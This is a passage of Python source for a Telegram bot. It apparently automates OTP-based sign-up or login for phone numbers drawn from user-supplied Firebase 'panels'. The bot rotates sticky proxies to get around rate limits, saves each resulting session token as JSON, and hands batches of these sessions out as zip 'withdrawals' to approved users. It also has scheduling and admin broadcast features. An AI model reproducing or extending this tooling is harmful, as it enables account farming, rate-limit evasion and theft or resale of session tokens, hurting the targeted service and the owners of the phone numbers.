        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(uid))
        return
    if text == "📤 Withdraw":
        stock = len(u_ready_json_files(uid))
        context.user_data["await_withdraw"] = True
        await update.message.reply_text(f"📦 Stock: *{stock}* JSON. Enter quantity or `/cancel`.", parse_mode="Markdown")
        return
    if text == "🚪 Reset":
        btask = user_batch_tasks.get(uid)
        if btask and not btask.done():
            user_batch_stop[uid] = True
            btask.cancel()
        user_batch_running[uid] = False
        wiped = u_wipe_store(uid)
        await update.message.reply_text(
            f"✅ *Reset Complete*\nUsed: `{wiped['numbers']}` | Ready: `{wiped['ready']}` | Withdrawn: `{wiped['withdrawn']}`",
            parse_mode="Markdown",
            reply_markup=main_keyboard(uid),
        )
        return

async def document_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if update.effective_chat.type != "private":
        return
    uid = update.effective_user.id if update.effective_user else update.effective_chat.id
    if not is_approved(uid):
        return
    doc = update.message.document
    if not doc:
        return
    orig_name = doc.file_name or f"file_{int(time.time())}"
    raw = await (await context.bot.get_file(doc.file_id)).download_as_bytearray()
    try:
        decoded = raw.decode("utf-8")
    except UnicodeDecodeError:
        decoded = raw.decode("latin-1", errors="replace")

    if context.user_data.get("awaiting_fb_add"):
        added, errors = [], []
        for c in _extract_firebase_candidates_from_text(decoded):
            try:
                norm = _normalize_fb_url(c)
                add_firebase_url(uid, norm)
                if norm not in added:
                    added.append(norm)
            except Exception as e:
                errors.append(f"{c}: {e}")
        lines = [f"📄 `{orig_name}`", f"✅ Added: *{len(added)}*", f"❌ Skipped: *{len(errors)}*", f"🔥 Total: *{len(load_firebase_urls(uid))}*"]
        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_txt_convert"):
        out_name = f"{os.path.splitext(orig_name)[0]}.txt"
        bio = io.BytesIO(decoded.encode("utf-8"))
        bio.name = out_name
        await update.message.reply_document(document=bio, filename=out_name, caption=f"✅ `{orig_name}` ➔ `{out_name}`", parse_mode="Markdown")
        return

    await update.message.reply_text("ℹ️ Tap *➕ Add Firebase* or *📄 Convert to TXT* first.", parse_mode="Markdown")

async def free_text_handler(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global schedule_task, schedule_target_dt
    if update.effective_chat.type != "private":
        return
    chat_id = update.effective_chat.id
    uid = update.effective_user.id if update.effective_user else chat_id
    if not is_approved(uid):
        return
    txt = (update.message.text or "").strip()

    if context.user_data.get("awaiting_batch_start"):
        if txt.lower() in ("/cancel", "cancel"):
            context.user_data.pop("awaiting_batch_start", None)
            await update.message.reply_text("Cancelled.", reply_markup=main_keyboard(uid))
            return
        urls = load_firebase_urls(uid)
        digits = re.sub(r"\D", "", txt)
        if not digits or not (1 <= int(digits) <= len(urls)):
            await update.message.reply_text(f"❌ Enter 1..{len(urls)} or `/cancel`.", parse_mode="Markdown")
            return
        context.user_data.pop("awaiting_batch_start", None)
        start_num = int(digits)
        user_batch_running[uid] = True
        user_batch_stop[uid] = False
        user_batch_tasks[uid] = asyncio.create_task(run_batch(context.application, uid, chat_id, start_panel=start_num))
        await update.message.reply_text(f"🚀 Started from panel *{start_num}/{len(urls)}*…", parse_mode="Markdown", reply_markup=running_keyboard())
        return

    if context.user_data.get("awaiting_add_admin") and is_admin(uid):
        context.user_data.pop("awaiting_add_admin", None)
        digits = re.sub(r"\D", "", txt)
        if len(digits) < 5:
            await update.message.reply_text("❌ Invalid User ID.")
            return
        target_uid = int(digits)
        grant_bot_access(target_uid)
        await update.message.reply_text(f"✅ Access granted to `{target_uid}`.", parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_broadcast") and is_admin(uid):
        context.user_data.pop("awaiting_broadcast", None)
        ok_cnt = fail_cnt = 0
        for tid in set(ADMIN_IDS) | set(bot_users.keys()):
            try:
                await context.bot.send_message(chat_id=tid, text=txt)
                ok_cnt += 1
            except Exception:
                fail_cnt += 1
        await update.message.reply_text(f"📢 Broadcast done: *{ok_cnt}* sent, *{fail_cnt}* failed.", parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_schedule_time"):
        day_choice = context.user_data.pop("awaiting_schedule_time")
        target_dt = _parse_schedule_time(day_choice, txt)
        if not target_dt:
            await update.message.reply_text("❌ Use `18:30` or `06:30 PM`.", parse_mode="Markdown")
            return
        if schedule_task and not schedule_task.done():
            schedule_task.cancel()
        schedule_target_dt = target_dt
        schedule_task = asyncio.create_task(scheduled_job_runner(context.application, uid, chat_id, target_dt))
        await update.message.reply_text(f"✅ Scheduled `{target_dt.strftime('%Y-%m-%d %H:%M')}`.", parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("awaiting_proxy_add"):
        context.user_data.pop("awaiting_proxy_add", None)
        added = [u_proxy_add(uid, l)[1] for l in txt.splitlines() if u_proxy_add(uid, l)[0]]
        await update.message.reply_text(f"✅ Added *{len(added)}* proxy(ies). Total: *{len(u_proxy_list(uid))}*", parse_mode="Markdown", reply_markup=main_keyboard(uid))
        return

    if context.user_data.get("await_withdraw"):
        context.user_data.pop("await_withdraw", None)
        stock = len(u_ready_json_files(uid))
        qty = int(re.sub(r"\D", "", txt) or "0")
        if not (1 <= qty <= stock):
            await update.message.reply_text(f"❌ Stock: {stock}.")
            return
        files = u_take_json_files(uid, qty)
        bio = io.BytesIO()
        with zipfile.ZipFile(bio, "w", zipfile.ZIP_DEFLATED) as zf:
            for p in files:
                zf.write(p, arcname=os.path.basename(p))
        bio.seek(0)
        bio.name = f"{uid}_{qty}.zip"
        await update.message.reply_document(document=bio, filename=bio.name, caption=f"Withdrew {qty}. Left: {len(u_ready_json_files(uid))}.")
        return

    if context.user_data.get("awaiting_fb_add"):
        added, errors = [], []
        for c in _extract_firebase_candidates_from_text(txt):
            try:
                norm = _normalize_fb_url(c)
                add_firebase_url(uid, norm)
                if norm not in added:
                    added.append(norm)
            except Exception as e:
                errors.append(f"{c}: {e}")
        lines = (["✅ *Added:*"] + [f"• `{_short(u)}`" for u in added] if added else []) + (["\n❌ *Skipped:*"] + [f"• {e}" for e in errors] if errors else []) + [f"\n🔥 Total: *{len(load_firebase_urls(uid))}*"]
        await _send_long_msg(update.message, "\n".join(lines), reply_markup=main_keyboard(uid))
        return

    manual = context.user_data.get("manual")
    if manual:
        step = manual.get("step")
        if step == "phone":
            phone = _clean_phone(txt)
            if not phone:
                await update.message.reply_text("❌ Enter valid 10-digit number.")
                return
            pool_tok = _proxy_pool_ctx.set(u_proxy_list(uid))
            pin_tok = _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
            try:
                res = await request_otp(phone)
            finally:
                _proxy_ctx.reset(pin_tok)
                _proxy_pool_ctx.reset(pool_tok)
            if not res.get("ok"):
                await update.message.reply_text(f"❌ OTP fail: {res.get('msg')}")
                context.user_data.pop("manual", None)
                return
            manual.update({"phone": phone, "pending": res, "step": "login_otp"})
            await update.message.reply_text(f"✅ OTP sent to `{phone}`. Enter OTP:", parse_mode="Markdown")
            return
        if step == "login_otp":
            otp = re.sub(r"\D", "", txt)
            phone = manual.get("phone") or ""
            pool_tok = _proxy_pool_ctx.set(u_proxy_list(uid))
            pin_tok = _proxy_ctx.set(u_sticky_proxy(uid, phone) or "")
            try:
                res = await verify_otp(manual.get("pending") or {}, otp, name=SIGNUP_NAME)
            finally:
                _proxy_ctx.reset(pin_tok)
                _proxy_pool_ctx.reset(pool_tok)
            context.user_data.pop("manual", None)
            if not res.get("ok"):
                await update.message.reply_text(f"❌ Verify fail: {res.get('msg')}")
                return
            session = _ensure_token(res["session"])
            txt_json = session_json_text(session)
            await _push_json(context.bot, uid, chat_id, phone, txt_json)
            await update.message.reply_text(f"🎉 Logged in `{phone}`\n```json\n{txt_json}\n```", parse_mode="Markdown")
            return

    await update.message.reply_text("🤷 Use keyboard buttons.", reply_markup=main_keyboard(uid))

async def schedule_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global automation_enabled, schedule_task, lock_loop_task, schedule_target_dt
    q = update.callback_query
    uid = q.from_user.id if q.from_user else 0
    if not is_approved(uid):
        await q.answer("🚫 Access Denied.", show_alert=True)
        return
    await q.answer()
    data = q.data or ""
    if data in ("sch:today", "sch:tomorrow"):
        context.user_data["awaiting_schedule_time"] = data.split(":", 1)[1]
        await _safe_edit(q, "⏰ Send target time (`18:30` or `06:30 PM`). Batch starts 3h before.")
    elif data == "sch:toggle":
        automation_enabled = not automation_enabled
        if automation_enabled:
            ensure_auto_lock_loop(context.application, uid, q.message.chat.id)
        else:
            if schedule_task and not schedule_task.done():
                schedule_task.cancel()
            schedule_target_dt = None
            if lock_loop_task and not lock_loop_task.done():
                lock_loop_task.cancel()
        await _safe_edit(q, f"Auto: *{'ON' if automation_enabled else 'OFF'}*", reply_markup=schedule_keyboard())
    elif data == "sch:limits":
        lines = [f"⏳ *Limit Hits ({len(limit_hits)})*"] + [f"• `{ph}` — {inf.get('reason','')[:60]}" for ph, inf in list(limit_hits.items())[:20]]
        await _safe_edit(q, "\n".join(lines), reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("🧹 Clear", callback_data="sch:limits_clear")]]))
    elif data == "sch:limits_clear":
        limit_hits.clear()
        save_limit_hits()
        await _safe_edit(q, "🧹 Cleared.", reply_markup=schedule_keyboard())

async def fb_del_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id if q.from_user else 0
    if not is_approved(uid):
        await q.answer("🚫 Access Denied.", show_alert=True)
        return
    await q.answer()
    data = q.data or ""
    urls = load_firebase_urls(uid)
    if data == "fb_del_all":
        clear_firebase_urls(uid)
        await _safe_edit(q, "🗑 All removed.")
    elif data.startswith("fb_del:"):
        idx = int(data.split(":", 1)[1])
        if 0 <= idx < len(urls):
            removed = urls.pop(idx)
            save_firebase_urls(uid, urls)
            await _safe_edit(q, f"🗑 Removed `{_short(removed)}`")

async def proxy_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id if q.from_user else 0
    if not is_approved(uid):
        await q.answer("🚫 Access Denied.", show_alert=True)
        return
    await q.answer()
    data = q.data or ""
    if data == "px:add":
        context.user_data["awaiting_proxy_add"] = True
        await _safe_edit(q, "📥 Send proxies, one per line.")
    elif data == "px:clear":
        u_proxy_clear(uid)
        await _safe_edit(q, "🧹 Cleared.")
    elif data == "px:rm":
        plist = u_proxy_list(uid)
        rows = [[InlineKeyboardButton(f"❌ {mask_proxy(p)}", callback_data=f"px:del:{i}")] for i, p in enumerate(plist[:20])]
        await _safe_edit(q, "Select proxy to remove:", reply_markup=InlineKeyboardMarkup(rows))
    elif data.startswith("px:del:"):
        idx = int(data.split(":")[2])
        ok, msg = u_proxy_remove(uid, idx)
        await _safe_edit(q, f"{'🗑 Removed' if ok else '❌'}: `{mask_proxy(msg)}`")

async def admin_callback(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    uid = q.from_user.id if q.from_user else 0
    if not is_admin(uid):
        await q.answer("🚫 Access Denied.", show_alert=True)
        return
    await q.answer()
    data = q.data or ""
    if data == "adm:close":
        await _safe_edit(q, "Closed.")
    elif data == "adm:broadcast":
        context.user_data["awaiting_broadcast"] = True
        await _safe_edit(q, "📢 Send broadcast message.")
    elif data == "adm:users":
        extra = [(u, r) for u, r in sorted(bot_users.items()) if u not in ADMIN_IDS and is_approved(u)]
        if not extra:
            await _safe_edit(q, "👥 No extra users.", reply_markup=admin_keyboard())
            return
        rows = [[InlineKeyboardButton(f"❌ {r.get('name','User')} ({u})", callback_data=f"adm:del_u:{u}")] for u, r in extra[:20]]
        await _safe_edit(q, "Select to revoke:", reply_markup=InlineKeyboardMarkup(rows))
    elif data.startswith("adm:del_u:"):
        target = int(data.split(":")[2])
        revoke_bot_access(target)
        await _safe_edit(q, f"🗑 Revoked `{target}`.", reply_markup=admin_keyboard())
    elif data == "adm:clear_fb":
        clear_firebase_urls(uid)
        await _safe_edit(q, "🔥 Cleared.", reply_markup=admin_keyboard())

async def _post_init(app: Application):
    await app.bot.set_my_commands([BotCommand("start", "Start bot & open menu")])

def main():
    load_admins()
    load_bot_users()
    load_locked_phones()
    load_limit_hits()

    app = Application.builder().token(BOT_TOKEN).post_init(_post_init).build()
    app.add_handler(CommandHandler("start", start_cmd, filters=filters.ChatType.PRIVATE))
    app.add_handler(
        MessageHandler(
            filters.ChatType.PRIVATE
            & filters.Regex(
                r"^(🚀 Run Batch|⏰ Schedule|✍️ Manual|📄 Convert to TXT|📊 Status|"
                r"➕ Add Firebase|📋 List Firebase|➖ Remove Firebase|🌐 Proxies|"
                r"📤 Withdraw|🚪 Reset|➕ Add Admin|🛠 Admin Panel|🛑 Stop Batch)$"
            ),
            button_handler,
        )
    )
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.Document.ALL, document_handler))
    app.add_handler(MessageHandler(filters.ChatType.PRIVATE & filters.TEXT & ~filters.COMMAND, free_text_handler))
    app.add_handler(CallbackQueryHandler(schedule_callback, pattern=r"^sch:"))
    app.add_handler(CallbackQueryHandler(fb_del_callback, pattern=r"^fb_del"))
    app.add_handler(CallbackQueryHandler(proxy_callback, pattern=r"^px:"))
    app.add_handler(CallbackQueryHandler(admin_callback, pattern=r"^adm:"))
    log.info(f"🌐 v5.2 merged ready · admins={sorted(ADMIN_IDS)} · name={SIGNUP_NAME}")
    app.run_polling(allowed_updates=Update.ALL_TYPES)

if __name__ == "__main__":
    main()
